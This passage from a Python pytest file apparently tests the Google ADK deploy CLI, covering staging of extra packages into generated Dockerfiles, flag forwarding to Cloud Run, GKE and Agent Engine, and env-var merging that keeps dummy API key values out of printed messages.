      'COPY --chown=myuser:myuser "my_extra_pkg/" "/app/my_extra_pkg/"'
      in dockerfile_content
  )
  assert 'ENV PYTHONPATH="/app:$PYTHONPATH"' in dockerfile_content


def test_to_agent_engine_extra_packages_missing_path_raises(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """A nonexistent extra_packages path should raise a ClickException."""
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  missing = tmp_path / "does_not_exist"

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
        extra_packages=[str(missing)],
    )

  assert "extra_packages path not found" in str(exc_info.value)


def test_to_agent_engine_extra_packages_from_config_file(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """The config-file `extra_packages` key should stage without being forwarded."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  extra_pkg = src_dir.parent / "cfg_pkg"
  extra_pkg.mkdir()
  (extra_pkg / "helper.py").write_text("VALUE = 1\n")
  config_file = src_dir.parent / "config.json"
  config_file.write_text(json.dumps({"extra_packages": [str(extra_pkg)]}))

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      agent_engine_config_file=str(config_file),
  )

  assert len(captured) == 1
  config = captured[0]
  assert "cfg_pkg" in config["source_packages"]
  assert "extra_packages" not in config


def test_to_agent_engine_config_file_relative_entry_resolves_to_agent_folder(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """Relative config-file entries resolve against the agent folder, not cwd."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  extra_pkg = src_dir / "local_pkg"
  extra_pkg.mkdir()
  (extra_pkg / "helper.py").write_text("VALUE = 1\n")
  config_file = src_dir / ".agent_engine_config.json"
  config_file.write_text(json.dumps({"extra_packages": ["local_pkg"]}))

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
  )

  assert len(captured) == 1
  assert "local_pkg" in captured[0]["source_packages"]


def test_cli_deploy_agent_engine_passes_extra_packages(tmp_path: Path) -> None:
  """Repeatable --extra_packages should reach to_agent_engine as a list."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_agent_engine"
  ) as mock_to_agent_engine:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "agent_engine",
            "--extra_packages=pkg_a",
            "--extra_packages=pkg_b",
            str(agent_dir),
        ],
        catch_exceptions=False,
    )
    assert result.exit_code == 0
    mock_to_agent_engine.assert_called_once()
    _, kwargs = mock_to_agent_engine.call_args
    assert kwargs["extra_packages"] == ["pkg_a", "pkg_b"]


def test_cli_deploy_cloud_run_passes_extra_packages(tmp_path: Path) -> None:
  """Repeatable --extra_packages should reach run as a list."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.run", autospec=True
  ) as mock_run:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "cloud_run",
            "--extra_packages=pkg_a",
            "--extra_packages=pkg_b",
            str(agent_dir),
        ],
        catch_exceptions=False,
    )
    assert result.exit_code == 0
    mock_run.assert_called_once()
    _, kwargs = mock_run.call_args
    assert kwargs["provider"] == "cloud_run"
    assert kwargs["extra_packages"] == ["pkg_a", "pkg_b"]


def test_cli_deploy_gke_passes_extra_packages(tmp_path: Path) -> None:
  """Repeatable --extra_packages should reach to_gke as a list."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_gke", autospec=True
  ) as mock_to_gke:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "gke",
            "--extra_packages=pkg_a",
            "--extra_packages=pkg_b",
            str(agent_dir),
        ],
        catch_exceptions=False,
    )
    assert result.exit_code == 0
    mock_to_gke.assert_called_once()
    _, kwargs = mock_to_gke.call_args
    assert kwargs["extra_packages"] == ["pkg_a", "pkg_b"]


def test_to_agent_engine_extra_packages_single_file_uses_file_form_copy(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """A single-file extra package is staged and copied with the file-form COPY."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"
  extra_file = src_dir.parent / "my_helper.py"
  extra_file.write_text("VALUE = 1\n")

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      extra_packages=[str(extra_file)],
  )

  assert (tmp_dir / "my_helper.py").is_file()
  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  # File form: no trailing slash on either side of the COPY.
  assert (
      'COPY --chown=myuser:myuser "my_helper.py" "/app/my_helper.py"'
      in dockerfile_content
  )
  assert '"my_helper.py/"' not in dockerfile_content
  assert "my_helper.py" in captured[0]["source_packages"]


def test_to_agent_engine_extra_packages_conflicting_name_raises(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """A package basename that collides with a reserved name raises."""
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  reserved_pkg = src_dir.parent / "Dockerfile"
  reserved_pkg.mkdir()

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
        extra_packages=[str(reserved_pkg)],
    )

  assert "conflicting name" in str(exc_info.value)


def test_to_agent_engine_extra_packages_duplicate_basename_raises(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """Two extra packages that share a basename raise a ClickException."""
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  pkg_a = tmp_path / "a" / "shared"
  pkg_b = tmp_path / "b" / "shared"
  pkg_a.mkdir(parents=True)
  pkg_b.mkdir(parents=True)

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
        extra_packages=[str(pkg_a), str(pkg_b)],
    )

  assert "conflicting name" in str(exc_info.value)


def test_to_agent_engine_extra_packages_dockerfile_keeps_inherited_pythonpath(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """The emitted PYTHONPATH prepends `/app` instead of discarding the old value."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"
  extra_pkg = src_dir.parent / "my_extra_pkg"
  extra_pkg.mkdir()
  (extra_pkg / "helper.py").write_text("VALUE = 1\n")

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      extra_packages=[str(extra_pkg)],
  )

  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert [
      line
      for line in dockerfile_content.splitlines()
      if line.startswith("ENV PYTHONPATH")
  ] == ['ENV PYTHONPATH="/app:$PYTHONPATH"']


def test_to_agent_engine_extra_packages_agents_name_raises(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """A package basename already staged in the build context raises."""
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  clashing_pkg = tmp_path / "outside" / "agents"
  clashing_pkg.mkdir(parents=True)

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
        extra_packages=[str(clashing_pkg)],
    )

  assert "conflicting name" in str(exc_info.value)


def test_to_agent_engine_extra_packages_requirements_txt_is_not_clobbered(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """An extra package named requirements.txt leaves the agent's file intact."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"
  extra_file = tmp_path / "outside" / "requirements.txt"
  extra_file.parent.mkdir(parents=True)
  extra_file.write_text("some-unrelated-package\n")

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      extra_packages=[str(extra_file)],
  )

  assert (
      "google-adk[a2a]=="
      in (tmp_dir / "agents" / "agent" / "requirements.txt").read_text()
  )
  assert (tmp_dir / "requirements.txt").read_text() == (
      "some-unrelated-package\n"
  )


def test_to_cloud_run_dockerfile_trigger_oidc_options(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """to_cloud_run includes trigger OIDC options in the generated Dockerfile CMD."""
  src_dir = agent_dir(False, False)
  temp_dir = tmp_path / "cloud_run_temp"
  monkeypatch.setattr(
      subprocess, "run", lambda *a, **k: mock.MagicMock(returncode=0)
  )
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)

  cli_deploy.to_cloud_run(
      agent_folder=str(src_dir),
      temp_folder=str(temp_dir),
      project="my-project",
      region="us-central1",
      service_name="my-service",
      app_name="my-app",
      port=8000,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      adk_version="1.2.0",
      log_level="INFO",
      verbosity="INFO",
      trigger_sources="pubsub,eventarc",
      trigger_oidc_audience="https://my-service.run.app",
      trigger_oidc_service_accounts="sa@project.iam.gserviceaccount.com",
  )

  dockerfile_content = (temp_dir / "Dockerfile").read_text()
  assert "--trigger_sources=pubsub,eventarc" in dockerfile_content
  assert (
      "--trigger_oidc_audience=https://my-service.run.app" in dockerfile_content
  )
  assert (
      "--trigger_oidc_service_accounts=sa@project.iam.gserviceaccount.com"
      in dockerfile_content
  )


def test_to_gke_dockerfile_trigger_oidc_options(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """to_gke includes trigger OIDC options in the generated Dockerfile CMD."""
  src_dir = agent_dir(False, False)
  temp_dir = tmp_path / "gke_temp"
  monkeypatch.setattr(
      subprocess, "run", lambda *a, **k: mock.MagicMock(returncode=0)
  )
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      temp_folder=str(temp_dir),
      project="my-project",
      region="us-central1",
      cluster_name="my-cluster",
      service_name="my-service",
      app_name="my-app",
      port=8000,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      adk_version="1.2.0",
      log_level="INFO",
      trigger_sources="pubsub,eventarc",
      trigger_oidc_audience="https://my-service.run.app",
      trigger_oidc_service_accounts="sa@project.iam.gserviceaccount.com",
  )

  dockerfile_content = (temp_dir / "Dockerfile").read_text()
  assert "--trigger_sources=pubsub,eventarc" in dockerfile_content
  assert (
      "--trigger_oidc_audience=https://my-service.run.app" in dockerfile_content
  )
  assert (
      "--trigger_oidc_service_accounts=sa@project.iam.gserviceaccount.com"
      in dockerfile_content
  )


@pytest.mark.parametrize(
    "provider, provider_args",
    [
        ("cloud_run", ["--project=my-project", "--region=us-central1"]),
        ("docker", []),
    ],
)
def test_cli_deploy_passes_each_allow_origin_as_its_own_argument(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
    provider: str,
    provider_args: List[str],
) -> None:
  """Every repeated --allow_origins reaches the deployed api_server."""
  src_dir = agent_dir(False, False)
  dockerfiles: List[str] = []

  class _FakeDeployer:

    def deploy(self, *, temp_folder: str, **_: Any) -> None:
      dockerfiles.append((Path(temp_folder) / "Dockerfile").read_text())

  monkeypatch.setattr(
      cli_deploy.DeployerFactory,
      "get_deployer",
      lambda _: _FakeDeployer(),
  )

  result = CliRunner().invoke(
      cli_tools_click.main,
      [
          "deploy",
          provider,
          *provider_args,
          f"--temp_folder={tmp_path / 'build'}",
          "--allow_origins=https://a.example.com",
          "--allow_origins=regex:https://.*\\.b\\.example\\.com",
          str(src_dir),
      ],
      catch_exceptions=False,
  )

  assert result.exit_code == 0, result.output
  assert len(dockerfiles) == 1
  assert _allow_origins_args(dockerfiles[0]) == [
      "--allow_origins=https://a.example.com",
      "--allow_origins=regex:https://.*\\.b\\.example\\.com",
  ]


@pytest.mark.parametrize(
    "adk_version, expect_flag",
    [
        ("2.1.0", False),
        ("2.1.99", False),
        ("2.2.0", True),
        ("2.3.0", True),
    ],
)
def test_to_agent_engine_gates_gemini_enterprise_flag_by_version(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    adk_version: str,
    expect_flag: bool,
) -> None:
  """The api_server flag is only emitted for versions that accept it."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"

  with mock.patch("click.secho") as mocked_secho:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version=adk_version,
    )

  dockerfile = (tmp_dir / "Dockerfile").read_text()
  assert ("--gemini_enterprise_app_name" in dockerfile) is expect_flag
  warned = any(
      "Omitting --gemini_enterprise_app_name" in call.args[0]
      for call in mocked_secho.call_args_list
  )
  assert warned is not expect_flag


def test_to_agent_engine_env_vars_override_reports_names_only(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """The env_vars override notice names the variables without their values."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  (src_dir / ".env").write_text(
      'GOOGLE_API_KEY="secret-key-value"\nOTHER_VAR="other-secret-value"\n'
  )
  config_file = src_dir.parent / "config.json"
  config_file.write_text(json.dumps({"env_vars": {"FROM_CONFIG": "kept"}}))

  with mock.patch("click.echo") as mocked_echo:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
        agent_engine_config_file=str(config_file),
    )

  messages = [str(c[0][0]) for c in mocked_echo.call_args_list if c[0]]
  assert not [m for m in messages if "secret-key-value" in m]
  assert not [m for m in messages if "other-secret-value" in m]
  override_messages = [m for m in messages if "Overriding env_vars" in m]
  assert len(override_messages) == 1
  assert "GOOGLE_API_KEY" in override_messages[0]
  assert "OTHER_VAR" in override_messages[0]
  # The values are still deployed, only the terminal output omits them.
  assert captured[0]["env_vars"]["GOOGLE_API_KEY"] == "secret-key-value"


@pytest.mark.parametrize(
    "dotenv, config_env_vars, expected_env_vars",
    [
        pytest.param(
            None,
            {"MY_SETTING": "keep-me"},
            {
                "MY_SETTING": "keep-me",
                "GOOGLE_CLOUD_AGENT_ENGINE_ENABLE_TELEMETRY": "true",
                "ADK_CAPTURE_MESSAGE_CONTENT_IN_SPANS": "false",
            },
            id="keeps_config_env_vars",
        ),
        pytest.param(
            None,
            {
                "GOOGLE_CLOUD_AGENT_ENGINE_ENABLE_TELEMETRY": "false",
                "ADK_CAPTURE_MESSAGE_CONTENT_IN_SPANS": "true",
            },
            {
                "GOOGLE_CLOUD_AGENT_ENGINE_ENABLE_TELEMETRY": "true",
                "ADK_CAPTURE_MESSAGE_CONTENT_IN_SPANS": "true",
            },
            id="flag_sets_telemetry_on_and_keeps_capture_setting",
        ),
        pytest.param(
            None,
            None,
            {
                "GOOGLE_CLOUD_AGENT_ENGINE_ENABLE_TELEMETRY": "true",
                "ADK_CAPTURE_MESSAGE_CONTENT_IN_SPANS": "false",
            },
            id="null_config_env_vars",
        ),
        pytest.param(
            'FROM_DOTENV="1"\n',
            {"FROM_CONFIG": "replaced-by-dotenv"},
            {
                "FROM_DOTENV": "1",
                "GOOGLE_CLOUD_AGENT_ENGINE_ENABLE_TELEMETRY": "true",
                "ADK_CAPTURE_MESSAGE_CONTENT_IN_SPANS": "false",
            },
            id="dotenv_takes_precedence_over_config",
        ),
    ],
)
def test_to_agent_engine_otel_to_cloud_adds_to_deployed_env_vars(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    dotenv: str | None,
    config_env_vars: dict[str, str] | None,
    expected_env_vars: dict[str, str],
) -> None:
  """`--otel_to_cloud` adds its variables to the env_vars it deploys."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  if dotenv is not None:
    (src_dir / ".env").write_text(dotenv)
  config_file = src_dir.parent / "config.json"
  config_file.write_text(json.dumps({"env_vars": config_env_vars}))

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      agent_engine_config_file=str(config_file),
      otel_to_cloud=True,
  )

  assert captured[0]["env_vars"] == expected_env_vars


# pylint: disable=redefined-outer-name
@pytest.mark.parametrize(
    "dotenv, config, otel_to_cloud, expected_env_vars",
    [
        pytest.param(
            None,
            {"env_vars": {"MY_SETTING": "keep-me"}},
            False,
            {
                "MY_SETTING": "keep-me",
                "GOOGLE_GENAI_USE_ENTERPRISE": "1",
                "GOOGLE_API_KEY": "flag-key",
            },
            id="keeps_config_env_vars",
        ),
        pytest.param(
            None,
            {
                "env_vars": {
                    "MY_SETTING": "keep-me",
                    "GOOGLE_API_KEY": "config-key",
                }
            },
            False,
            {
                "MY_SETTING": "keep-me",
                "GOOGLE_GENAI_USE_ENTERPRISE": "1",
                "GOOGLE_API_KEY": "flag-key",
            },
            id="flag_replaces_config_api_key",
        ),
        pytest.param(
            None,
            {"env_vars": None},
            False,
            {
                "GOOGLE_GENAI_USE_ENTERPRISE": "1",
                "GOOGLE_API_KEY": "flag-key",
            },
            id="null_config_env_vars",
        ),
        pytest.param(
            None,
            {},
            False,
            {
                "GOOGLE_GENAI_USE_ENTERPRISE": "1",
                "GOOGLE_API_KEY": "flag-key",
            },
            id="config_without_env_vars",
        ),
        pytest.param(
            None,
            None,
            False,
            {
                "GOOGLE_GENAI_USE_ENTERPRISE": "1",
                "GOOGLE_API_KEY": "flag-key",
            },
            id="no_config_file",
        ),
        pytest.param(
            "",
            {"env_vars": {"MY_SETTING": "keep-me"}},
            False,
            {
                "MY_SETTING": "keep-me",
                "GOOGLE_GENAI_USE_ENTERPRISE": "1",
                "GOOGLE_API_KEY": "flag-key",
            },
            id="empty_dotenv_keeps_config_env_vars",
        ),
        pytest.param(
            'FROM_DOTENV="1"\n',
            {"env_vars": {"FROM_CONFIG": "replaced-by-dotenv"}},
            False,
            {
                "FROM_DOTENV": "1",
                "GOOGLE_GENAI_USE_ENTERPRISE": "1",
                "GOOGLE_API_KEY": "flag-key",
            },
            id="dotenv_takes_precedence_over_config",
        ),
        pytest.param(
            'GOOGLE_API_KEY="dotenv-key"\nFROM_DOTENV="1"\n',
            {"env_vars": {"FROM_CONFIG": "replaced-by-dotenv"}},
            False,
            {
                "FROM_DOTENV": "1",
                "GOOGLE_GENAI_USE_ENTERPRISE": "1",
                "GOOGLE_API_KEY": "flag-key",
            },
            id="flag_replaces_dotenv_api_key",
        ),
        pytest.param(
            None,
            {"env_vars": {"MY_SETTING": "keep-me"}},
            True,
            {
                "MY_SETTING": "keep-me",
                "GOOGLE_GENAI_USE_ENTERPRISE": "1",
                "GOOGLE_API_KEY": "flag-key",
                "GOOGLE_CLOUD_AGENT_ENGINE_ENABLE_TELEMETRY": "true",
                "ADK_CAPTURE_MESSAGE_CONTENT_IN_SPANS": "false",
            },
            id="with_otel_to_cloud",
        ),
    ],
)
def test_to_agent_engine_api_key_adds_to_deployed_env_vars(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    dotenv: str | None,
    config: dict[str, Any] | None,
    otel_to_cloud: bool,
    expected_env_vars: dict[str, str],
) -> None:
  """`--api_key` adds its variables to the env_vars it deploys."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  # Express Mode passes no project, and the gcloud lookup finds none either.
  monkeypatch.setattr(
      subprocess,
      "run",
      lambda *a, **k: types.SimpleNamespace(stdout="\n"),
  )
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  if dotenv is not None:
    (src_dir / ".env").write_text(dotenv)
  config_file = None
  if config is not None:
    config_file = src_dir.parent / "config.json"
    config_file.write_text(json.dumps(config))

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      api_key="flag-key",
      adk_version="1.2.0",
      agent_engine_config_file=str(config_file) if config_file else None,
      otel_to_cloud=otel_to_cloud,
  )

  assert captured[0]["env_vars"] == expected_env_vars


@pytest.mark.parametrize(
    "dotenv, config_env_vars, expected_notice",
    [
        pytest.param(
            None,
            {"GOOGLE_API_KEY": "replaced-key-value"},
            "Ignoring GOOGLE_API_KEY in agent platform config env_vars",
            id="config_has_api_key",
        ),
        pytest.param(
            'GOOGLE_API_KEY="replaced-key-value"\n',
            {"MY_SETTING": "keep-me"},
            "Ignoring GOOGLE_API_KEY in .env",
            id="dotenv_has_api_key",
        ),
        pytest.param(
            None,
            {"MY_SETTING": "keep-me"},
            None,
            id="no_api_key_to_replace",
        ),
    ],
)
def test_to_agent_engine_api_key_notice_when_replacing_api_key(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    dotenv: str | None,
    config_env_vars: dict[str, str],
    expected_notice: str | None,
) -> None:
  """`--api_key` says which key it replaces, without printing the values."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  monkeypatch.setattr(
      subprocess,
      "run",
      lambda *a, **k: types.SimpleNamespace(stdout="\n"),
  )
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  if dotenv is not None:
    (src_dir / ".env").write_text(dotenv)
  config_file = src_dir.parent / "config.json"
  config_file.write_text(json.dumps({"env_vars": config_env_vars}))

  with mock.patch("click.secho") as mocked_secho:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        api_key="flag-key-value",
        adk_version="1.2.0",
        agent_engine_config_file=str(config_file),
    )

  messages = [str(c[0][0]) for c in mocked_secho.call_args_list if c[0]]
  notices = [m for m in messages if "Ignoring GOOGLE_API_KEY" in m]
  if expected_notice is None:
    assert not notices
  else:
    assert len(notices) == 1
    assert expected_notice in notices[0]
  assert not [m for m in messages if "replaced-key-value" in m]
  assert not [m for m in messages if "flag-key-value" in m]
  assert captured[0]["env_vars"]["GOOGLE_API_KEY"] == "flag-key-value"


@pytest.mark.parametrize(
    "config_env_vars",
    [
        pytest.param(["MY_SETTING"], id="list"),
        pytest.param("MY_SETTING=1", id="string"),
        pytest.param([], id="empty_list"),
        pytest.param("", id="empty_string"),
        pytest.param(False, id="false"),
    ],
)
@pytest.mark.parametrize(
    "flag_kwargs",
    [
        pytest.param({"api_key": "flag-key"}, id="api_key"),
        pytest.param(
            {
                "project": "my-gcp-project",
                "region": "us-central1",
                "otel_to_cloud": True,
            },
            id="otel_to_cloud",
        ),
    ],
)
def test_to_agent_engine_rejects_non_object_config_env_vars(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    flag_kwargs: dict[str, Any],
    config_env_vars: Any,
) -> None:
  """A flag that adds env_vars rejects config env_vars that are not an object."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  monkeypatch.setattr(
      subprocess,
      "run",
      lambda *a, **k: types.SimpleNamespace(stdout="\n"),
  )
  captured: list[dict[str, Any]] = []
  created: list[Any] = []
  recording_agentplatform = _make_recording_agentplatform(captured, created)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  config_file = src_dir.parent / "config.json"
  config_file.write_text(json.dumps({"env_vars": config_env_vars}))

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        adk_version="1.2.0",
        agent_engine_config_file=str(config_file),
        **flag_kwargs,
    )

  assert exc_info.value.message == (
      "env_vars in agent platform config must be a JSON object."
  )
  assert not created
  assert not captured


def test_to_agent_engine_uses_dotenv_api_key_for_express_mode(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """Without `--api_key` or a project, the `.env` GOOGLE_API_KEY is used."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  monkeypatch.setattr(
      subprocess,
      "run",
      lambda *a, **k: types.SimpleNamespace(stdout="\n"),
  )
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  (src_dir / ".env").write_text('GOOGLE_API_KEY="dotenv-key"\n')

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      adk_version="1.2.0",
  )

